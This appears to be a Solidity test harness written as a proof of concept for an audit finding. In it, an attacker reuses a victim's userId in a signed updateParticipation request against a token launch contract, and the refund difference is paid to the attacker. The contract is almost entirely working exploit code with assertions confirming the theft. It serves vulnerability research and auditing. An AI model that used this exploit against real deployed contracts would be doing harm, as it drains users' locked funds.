// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal protocol configuration (manager sets up an active group)
        _setupLaunchGroup();

        _victim(user1);
        _attacker(user2);
        _protocol(address(launch));

        // Victim participates normally: 1000 tokens => 1000 currency locked
        _victimParticipate();

        uint256 victimBalBefore = currency.balanceOf(user1);
        uint256 attackerBalBefore = currency.balanceOf(user2);

        // Attacker (user2, an ordinary funded user) obtains a signed update request
        // carrying the SAME userId as the victim, and updates the VICTIM's
        // participation. The refund of the difference is paid to msg.sender (attacker).
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: "attackerNewParticipationId0001",
            userId: testUserId,
            userAddress: user2,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(upd));

        vm.prank(user2);
        launch.updateParticipation(upd, sig);

        // Attacker extracted the victim's currency difference without spending anything
        assertEq(
            currency.balanceOf(user2),
            attackerBalBefore + 500 * 10 ** launch.tokenDecimals(),
            "attacker stole victim funds via updateParticipation"
        );
        // Victim's original participation was zeroed out
        ParticipationInfo memory prevInfo = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(prevInfo.currencyAmount, 0, "victim participation drained");
        assertEq(currency.balanceOf(user1), victimBalBefore, "victim balance unchanged (funds came from contract)");
    }

    function _victimParticipate() private {
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(request, sig);
        vm.stopPrank();
    }
}
